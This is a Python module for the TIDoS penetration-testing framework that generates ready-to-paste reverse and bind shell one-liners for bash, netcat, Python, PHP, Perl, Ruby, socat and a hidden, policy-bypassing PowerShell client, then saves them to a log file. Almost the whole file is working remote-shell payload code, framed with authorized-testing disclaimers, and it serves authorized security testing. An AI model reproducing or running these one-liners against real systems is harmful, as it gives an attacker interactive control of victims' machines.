#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#
#-:-:-:-:-:-:-:-:-:-:-:-:#
#    TIDoS Framework     #
#-:-:-:-:-:-:-:-:-:-:-:-:#

# This module requires TIDoS Framework
# https://github.com/0xInfection/TIDoS-Framework

"""Reverse / bind shell one-liner generator for authorized post-exploitation."""

from __future__ import annotations

import os

from core.methods import modkit as kit
from core.methods.print import title

info = ("Generates ready-to-paste reverse- or bind-shell one-liners across many languages "
        "(bash, nc, python3, php, perl, ruby, socat and PowerShell) for a given LHOST/LPORT, "
        "and saves them under tmp/logs/<host>-logs/. Set TYPE=bind for a listener on the "
        "target instead of a call-back. This only generates payloads -- nothing is sent to any "
        "target. Use it only against systems you are authorized to test.")
searchinfo = "Reverse-shell generator"
properties = {
    "LHOST": ["Your listener IP/host for a reverse shell (required for TYPE=reverse)", ""],
    "LPORT": ["Listener port (default 4444)", ""],
    "TYPE": ["reverse (call back to you) or bind (listen on the target) -- default reverse", ""],
    "SHELL": ["Shell to spawn on the target (default /bin/sh)", ""],
}


def reverse_payloads(lhost: str, lport, shell: str = "/bin/sh") -> list[tuple[str, str]]:
    h, p, s = lhost, lport, shell
    return [
        ("bash /dev/tcp", f"{s} -i >& /dev/tcp/{h}/{p} 0>&1"),
        ("bash (fd 5)", f"bash -i 5<> /dev/tcp/{h}/{p} 0<&5 1>&5 2>&5"),
        ("nc -e", f"nc {h} {p} -e {s}"),
        ("nc (mkfifo)",
         f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|{s} -i 2>&1|nc {h} {p} >/tmp/f"),
        ("python3",
         "python3 -c 'import socket,subprocess,os;"
         f's=socket.socket();s.connect(("{h}",{p}));'
         "[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
         f'subprocess.call(["{s}","-i"])\''),
        ("php",
         f'php -r \'$s=fsockopen("{h}",{p});exec("{s} -i <&3 >&3 2>&3");\''),
        ("perl",
         f'perl -e \'use Socket;$i="{h}";$p={p};'
         'socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));'
         'if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");'
         f'open(STDOUT,">&S");open(STDERR,">&S");exec("{s} -i");}};\''),
        ("ruby",
         f'ruby -rsocket -e\'f=TCPSocket.open("{h}",{p}).to_i;'
         f'exec sprintf("{s} -i <&%d >&%d 2>&%d",f,f,f)\''),
        ("socat",
         f"socat TCP:{h}:{p} EXEC:{s},pty,stderr,setsid,sigint,sane"),
        ("powershell",
         f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object "
         f"System.Net.Sockets.TCPClient('{h}',{p});$st=$c.GetStream();"
         "[byte[]]$b=0..65535|%{0};while(($i=$st.Read($b,0,$b.Length)) -ne 0)"
         "{$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);"
         "$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';"
         "$sby=([text.encoding]::ASCII).GetBytes($sb2);"
         "$st.Write($sby,0,$sby.Length);$st.Flush()}\""),
    ]


def bind_payloads(lport, shell: str = "/bin/sh") -> list[tuple[str, str]]:
    p, s = lport, shell
    return [
        ("nc -e", f"nc -lvp {p} -e {s}"),
        ("nc (mkfifo)",
         f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|{s} -i 2>&1|nc -lvp {p} >/tmp/f"),
        ("python3",
         "python3 -c 'import socket,subprocess,os;s=socket.socket();"
         "s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);"
         f's.bind(("0.0.0.0",{p}));s.listen(1);c,a=s.accept();'
         "[os.dup2(c.fileno(),fd) for fd in (0,1,2)];"
         f'subprocess.call(["{s}","-i"])\''),
        ("socat",
         f"socat TCP-LISTEN:{p},reuseaddr,fork EXEC:{s},pty,stderr,setsid,sigint,sane"),
    ]


def _port(raw: str) -> int | None:
    try:
        port = int(raw)
    except ValueError:
        return None
    return port if 1 <= port <= 65535 else None


def banner():
    print("""
   .---.
   |[o]|   {}
   |_._|   {}
   |   |
   '---'
""".format(title("Rev"), title("Shell")))


def revshell(web):
    banner()
    kind = (kit.option(properties, "TYPE", "Shell type (reverse/bind)", "reverse") or "reverse").lower()
    if kind not in ("reverse", "bind"):
        kit.bad(f"Unknown TYPE '{kind}'. Choose 'reverse' or 'bind'.")
        return
    port = _port(kit.option(properties, "LPORT", "Listener port", "4444") or "4444")
    if port is None:
        kit.bad("LPORT must be a port number between 1 and 65535.")
        return
    shell = kit.option(properties, "SHELL", "Shell to spawn", "/bin/sh") or "/bin/sh"

    if kind == "reverse":
        lhost = kit.option(properties, "LHOST", "Your listener IP/host", "").strip()
        if not lhost:
            kit.bad("LHOST is required for a reverse shell. Set LHOST=<your-ip>.")
            return
        payloads = reverse_payloads(lhost, port, shell)
        listener = f"nc -lvnp {port}"
    else:
        payloads = bind_payloads(port, shell)
        listener = f"nc -nv <target-ip> {port}"

    kit.good(f"{kind.capitalize()} shell payloads (port {port}, {shell}):")
    for label, payload in payloads:
        kit.found(label, payload)
    kit.found("Listener", listener)

    text = "\n".join(f"# {label}\n{payload}\n" for label, payload in payloads)
    text = f"# {kind} shell payloads -- authorized testing only\n# listener: {listener}\n\n" + text
    path = os.path.join(kit.logdir(web), "revshell.txt")
    try:
        with open(path, "w") as fh:
            fh.write(text)
        os.chmod(path, 0o600)
        kit.good(f"Saved to {path}")
    except OSError as e:
        kit.warn(f"Could not save the payloads: {e}")

    kit.warn("Use these only against systems you are authorized to test.")


def attack(web):
    revshell(web)
